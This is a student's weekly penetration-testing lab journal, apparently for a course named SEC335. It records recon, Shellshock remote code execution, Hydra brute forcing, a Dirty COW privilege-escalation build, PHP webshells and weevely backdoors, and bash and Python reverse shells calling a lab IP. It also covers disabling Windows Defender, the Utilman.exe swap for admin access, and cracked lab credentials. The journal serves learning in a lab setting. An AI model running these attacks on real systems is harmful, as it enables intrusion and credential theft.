All scripts for SEC335 will be located [here](https://github.com/cdbizzle/Tech-Journal/tree/master/SEC335)  
All Nmap related information will be located [here](https://github.com/cdbizzle/Tech-Journal/wiki/Nmap-Flag-Guide)

# Week 1
This week I configured Chrome Remote Desktop with my Kali VM, performed some passive recon, and reviewed NASA's standard operating procedure.  
***

### Passive Reconnaissance
Collecting information about the target system or organization through non-intrusive means. This includes open-source intelligence (OSINT) gathering, public information analysis, and social engineering.  

### theHarvester
Command to perform passive recon on a domain: `-d <URL> -b all`
# Week 2
### Activity 2.1 - Host Discovery
One liner to grab IPs in a sequence, send them one ping, confirm if they are up or down, and the output just the IPs that are up. Then output those IPs to a file.  
  
Using grep and cut:  
`for ip in $(seq 2 50); do ping -c 1 10.0.5.${ip} | grep "64 bytes" | cut -d ' ' -f 4 | cut -d ":" -f 1 >> sweep.txt; done`   
   
Using grep and regex:  
`or ip in $(seq 2 50); do ping -c 1 10.0.5.${ip} | grep "64 bytes" | grep -o -E "([0-9]{1,3}[\.]){3}[0-9]{1,3}" >> sweep.txt; done`  
  
Using grep and cut to perform a similar action using fping:  
`sudo fping -s -g 10.0.5.2 10.0.5.50 2>/dev/null | grep "is alive" | cut -d ' ' -f 1 >> sweep1.txt`  
   
Using nmap:  
`sudo nmap -n -sn 10.0.5.2-50 | grep -o -E "([0-9]{1,3}[\.]){3}[0-9]{1,3}" >> sweep3.txt`  
  
All week 2 scripts are located [here](https://github.com/cdbizzle/Tech-Journal/tree/master/SEC335/Week2)

### Reflection
This week I learned about `cut` and got a greater understanding of `grep`. I also strengthened by bash scripting skills. Additionally, I learned about using regex to pull an IP using grep.  
  
In the port scanning activities I learned about different Nmap flags and how to use them. I ran into an issue where Nmap would not guess the OS of my Windows machine. I tried adding the `-O` flag and the `--osscan-guess` flag but did not have any luck.  
# Week 3
All DNS enumeration scripts have been uploaded to this repo. These are useful tools written in bash and powershell to automate DNS lookups. I also used regex with grep to organize output of nmap commands. 

To do a reverse DNS lookup with nmap:  
`sudo nmap -sL --dns-servers [DNS Server] [IP or Network] | grep -E "[\(]([0-9]{1,3}[\.]){3}[0-9]{1,3}[\)]" | awk '{print $5,$6}'`  
This command will output the results in a neat organized way where you can see the domain followed by the IP.  
### Reflection
This week I did not do much new that I hadn't done before but I did get a change to use nmap with greater functionality. This big thing I learned was about how reverse DNS lookups work using nmap.
# Week 4
- How you determined the versions of the two services exposed by cupcake  
Using `sudo nmap -sV [IP]` helps to determine the version. The `-sV` flag is used for determining version.
- How you dealt with parsing nmap result with nmaptocsv  
To install nmaptocsv:  
```
sudo apt update
sudo apt install python3-pip
sudo pip install nmaptocsv 
```
Using the nmaptocsv tool use the `-o` flag to output to a .csv file. Make sure to set the delimeter to comma by using the `-d` flag. For example, `-d ','`.  
- The techniques you used to invoke remote code execution  
To invoke remote code execution I used http-shellshock.
Using nmap:  
This command would execute `whoami`. Each native command has a file location and calling that file location will return the output of the command. For example in this command `whoami` is located at `/usr/bin/whoami`.  
  `sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /usr/bin/whoami" 10.0.5.23`
- The generation of a list of passwords and subsequent ssh bruteforce  
Based on the results of `cat /etc/passwd` on the target machine, I knew that most users on the machine had never logged in. This helped narrow down my search to only a few potential usernames. Using a hint in the lab I was able to narrow it down to one. Using rockyou.txt, which is built-in on Kali, I used `grep` to search for the username that I had identified:  
`cat rockyou.txt | grep "samwise"`  
This returned 28 potential passwords that included the name "samwise". I exported this list to a text file which I then used in my bruteforce attack. I used hydra for the bruteforce, my potential password list, IP of target, and then SSH as the method of attack:  
`sudo hydra -l samwise -P targetPasswordList.txt 10.0.5.23 -t 4 ssh`  
- Transfer of files using python and wget or any other mechanism you chose
To transfer files between my machine and the target I acquired the files needed for privilege escalation on my machine. I then set up a webserver on port 8494 using python3:  
`python3 -m http.server 8494`  
This allows you to use wget to pull down a file from the machine hosting the webserver to the local machine. This was done like this:  
`wget http://[Webserver IP]:8494/[Filename]`
- Compiling and running a privilege escalation exploit  
Use searchsploit to find exploit:  
`searchsploit Linux Kernel`  
Grab the exploit we want:
`searchsploit -m [Searchsploit ID]` in this lab I used the exploit with ID 40839  
Using technique outlined above, use wget and python to pull the file down on the target machine.  
Compile exploit and follow instructions t create a password for the user:  
`gcc 40839.c -o cow lpthread -lcrypt`  
Login with user created:  
`su - [Username]`
### Reflection
This week I learned a great deal about exploits, finding them, and then using them. This was the first time I had ever successfully exploited a vulnerability and it was a very interesting process. I am looking forward to learning more techniques similar to this.
# Week 5
In this lab I used new techniques to brute force passwords.
### CeWL
CeWL is used to create custom wordlists from a webpage.
Basic syntax: `cewl [IP/hostname]`  
Flags used:  
`-m [NUMBER]`: Used to specify the minimum word length pulled from web page  
`-w [OUTPUT FILE]`: Used to write the output to a file  
### RSMangler
RSMangler is used to take a wordlist and turn it into hundreds (or more) of potential passwords  
Basic syntax: `rsmangler -f [.TXT FILE]`  
Flags used:
`-f`: used to specify a wordlist  
`-m`: used to specify minimum mangled (output) word length  
`-x`: used to specify maximum mangled (output) word length  
It is good practice with RSMangler to only input a list of 3-6 words if using for SSH password crack. SSH bruteforce attacks with Hydra take significantly longer than http-post bruteforce attacks. 3-6 words of input can generate thousands of words of output with RSMangler.  
### Hydra
Used for login attacks
SSH bruteforce syntax: `sudo hydra -l [USERNAME] -P [PASSWORD LIST] ssh://[IP]`  
HTTP-POST bruteforce syntax: `sudo hydra -l [USERNAME] -P [PASSWORD LIST] http-post://[IP]`  
### Reflection
This lab was very interesting to me as it was the first time I was able to crack a password using Hydra. I also learned some really important skills around building password lists to make password cracking more reliable. Based on what I learned, no my personal passwords are not guessable. No they are not repeated, no they are not in rockyou.txt. I can improve them by making them longer and adding more special characters. I am already using uppercase, lowercase, numbers, and at least 1 special character in every password.  
## Single User Mode in Kali
- Reboot Kali, during boot up press space bar to get to options menu  
- Highlight "Kali GNU/Linux" and press "e"  
- On the bottom most line THAT IS NOT indented, add `single init=/bin/bash`  
![image](https://github.com/cdbizzle/Tech-Journal/assets/71033480/b8019693-fd02-4b4a-8ed3-e17743e3baa9)  
- Once terminal loads run: `mount -rw -o remount \`  
- Change root password: `passwd`  
- Access elevated terminal  
# Week 6
This week I learned about /etc/passwd and /etc/shadow in more depth. I also cracked passwords using hashes.
***
This screenshot shows an /etc/shadow entry with the salt and the password hashes circled. The red circle is the salt, the blue is the password.
![image](https://github.com/cdbizzle/Tech-Journal/assets/71033480/915c50da-56cc-4bca-8c6c-e13ac06c6596)  
  
The `unshadow` utility can be used to create a file that is useable in John the Ripper.  
![image](https://github.com/cdbizzle/Tech-Journal/assets/71033480/95ce8dfd-fcb1-4661-a17b-ef565ffc40e1)  
  
Reverse engineering an entry in the shadow file can be useful to understand how the passwords are being cracked using hashes,  
it can also provide proof that the password is correct.  
![image](https://github.com/cdbizzle/Tech-Journal/assets/71033480/ad88ab2c-b2eb-436c-a736-57136c61efe9)  
  
Hashcat can also be used for cracking passwords with hashes.  
![image](https://github.com/cdbizzle/Tech-Journal/assets/71033480/67a05060-b0bb-4506-a75a-17fb83272357)  
## Credentials Acquired
| user  | Password | Service |
| ------------- | ------------- | ------- |
| samwise | RosieRosie | http | 
| samwise.gamgee  | Mallorn79 | ssh |
| bilbo | Rivendell107 | http |
| bilbo.baggins | Frodo2013 | ssh |
| frodo | 1Brandywine | http |
| frodo.baggins | Strider2020 | ssh |
| pippin | adminPippin | http |
| peregrin.took | 28Peregrin | ssh |
| gandalf.grey | gandalfrockyou | ssh |
| galadriel | galadrielarwen111 | ssh |
| boromir | BoRomir2000Z | ssh |
  
### Reflection
This lab was interesting and it touched on new topics for me. Learning to crack passwords with hashes added a new tool to the inventory after using hydra for dictionary based web and ssh attacks in the past few weeks. This really goes to show how extensive passwords making cracking them significantly harder. The more complex the less likely it will be for someone to be able to use free tools and generate it for a dictionary.
# Week 7
The big thing that was new this week was setting up a backdoor for remote code execution on a target. Linked [here](https://github.com/cdbizzle/Tech-Journal/blob/master/SEC335/Week7/cole-simple-backdoor.php) is the code that I used, this was a simple php backdoor that I pulled from `/usr/share/webshells/php`. Using ftp I uploaded it and then accessed it via the webserver.  

Using built in nmap scripts against vulnerable targets:  
`sudo nmap -sC [TARGET IP]`  
This can be used to run the default scripts built into nmap against a target to find vulnerabilities and gain information using them.  
### Reflection
No big remarks from this lab other than what a pitiful job the sysadmin did setting up the ftp server. Pippin's sysadmin needs to update services and patch vulnerabilities to stop someone with little experience making their way into their system. Additionally, Pippin should not use the same password accords different services and should use more secure passwords that do not show up in rockyou.txt.
# Week 8
### Weevely - Lab 8.1
Generate backdoor: `weevely generate pass shell.php`  
Upload file to server: this will be done in whatever way is available for the target  
Connect: `weevely http://10.0.5.25/upload/shell.php pass`    
![image](https://github.com/cdbizzle/Tech-Journal/assets/71033480/e5550f1f-09be-4407-899e-f1e05c2de63e)   
### Reverse Shells
Bash:  
```
/bin/bash -i >& /dev/tcp/10.0.17.80/4449 0>&1
```   
Python: 
```
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.80",4449));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```   
Useful cheatsheet: https://highon.coffee/blog/reverse-shell-cheat-sheet/
### Turning off Windows Security
Open "Windows Security" app:  
![image](https://github.com/cdbizzle/Tech-Journal/assets/71033480/e93640e3-a905-4f6b-8f32-c932f75bdc0b)  
Click "Virus & threat protection":  
![image](https://github.com/cdbizzle/Tech-Journal/assets/71033480/c69dfe99-aafc-4341-b6ba-69ab3b7b417a)  
Navigate to "Virus & Threat protection settings":  
![image](https://github.com/cdbizzle/Tech-Journal/assets/71033480/72c7cb01-b52f-488c-929a-166e1b36cd55)  
Turn off following settings:  
![image](https://github.com/cdbizzle/Tech-Journal/assets/71033480/5f89a9ee-60ab-4e94-9396-ac503e056a5c)  
Windows Security homepage will now look like this:  
![image](https://github.com/cdbizzle/Tech-Journal/assets/71033480/a07de9eb-9b1e-4db4-83de-c53ba0635aec)  
### Reflection
In lab 8.1, I ran into a minor issue that gave me a lot of trouble. I had the URL wrong for the weevely connection. I wrote "uploads" not "upload"... this took a while to figure out and I even rebooted my device... Frustrating issue that I should have picked up on earlier. Will not make this mistake again.  
# Week 9
This week I looked in SQL injection and completed two labs.
### Reflection
9.2 - For this target I was able to access the flags without many issues thanks to a peer pointing me in the right direction. I started this lab trying to use an exploit that I thought would be useful but turned out it was not. A peer pointed me to the right exploit and from there I was able to figure the rest of the lab out without issue.
# Week 10
This week I looked at Linux permission vulnerabilities.
### Lab 10.1
Command to list files/directories and their permissions: `ls -l`   
Command to displayed detailed info about a file/directory: `stat [FILE/DIRECTORY]`  
Command to find suid programs: `find / -perm -4000 2>/dev/null`  
Command to find world writeable programs: `find / -type f -perm /o+w 2>/dev/null`  
_The sys and proc directories can give many false positives_
# Week 11
Nothing substantially new this week. All report documentation can be found [here within my Nancurunir Report](https://drive.google.com/file/d/1W_iWqxrqKQu2-3SqYf37KZ67_dRzL6NB/view?usp=sharing).
### Reflection
This was my first pentest report. This process is new to me and an exciting way of documenting my findings. Clear and concise documentation is incredibly important to making sure this report is as valuable as the test itself.
# Week 12 - Windows Physical Access
This week I used Kali live boot to add a new local admin user to a Windows machine.
***
### Items Needed
- Windows Machine (or VM)
- Kali Live Boot USB or ISO if using a VM (download [here](https://www.kali.org/get-kali/#kali-live))
### Adding new Local Admin User to Windows
- Plug Kali Live Boot USB into Windows machine
- Start Windows machine and press 'F2' to open the BIOS settings
- Use + key to move CD-ROM Drive to the top of the boot order
![image](https://github.com/cdbizzle/Tech-Journal/assets/71033480/905f0227-70c1-4edf-be89-3af767e6570a)  
  
- Press 'F10' to save and exit
- Shutdown and boot Windows machine to boot into Kali Live  
![image](https://github.com/cdbizzle/Tech-Journal/assets/71033480/f7858df7-b03b-4b34-b1d8-a71cbad530f5)
  
- Once booted into Kali open a terminal and run: `lsblk`  
![image](https://github.com/cdbizzle/Tech-Journal/assets/71033480/f60e6a1d-7dd5-4397-b67a-30388b299913)
  
- Find the partition that holds the Windows OS, this is going to be the large ~60GB partition (/dev/sd2 in this case)
- Create a directory to mount the partition to on the Desktop: `mkdir mountPoint`
- Mount the partition to the new directory: `sudo mount /dev/sd2 mountPoint/`
- Change directory to the /Windows/System32 within the new directory: `cd mountPoint/Windows/System32/`
- Move 'Utilman.exe' to a different name: `mv Utilman.exe UtilmanMOVED.exe`
- Copy 'cmd.exe' to 'Utilman.exe': `cp cmd.exe Utilman.exe`
- Shutdown and boot into Windows
- From the Windows login page, click on the 'Ease of Access' button in the bottom right corner
![image](https://github.com/cdbizzle/Tech-Journal/assets/71033480/8b075f58-0e34-4081-88b8-d6397fa4dc62)
  
- This will open 'cmd.exe' with admin privileges
- Create a new user: `net user [USERNAME] [PASSWORD] /add`
- Give new user admin privileges: `net localgroup Administrators [USERNAME] /add`
- Restart Windows machine
- New local admin user will now show up and be able to login
- Lastly, go back in and reset any changes made to System32 to original state
### Reflection
This was a really neat thing to learn as it goes to show how simple it is to gain access to any machine that you have physical access to. I look forward to getting to use the feature in the future with other physical security labs.


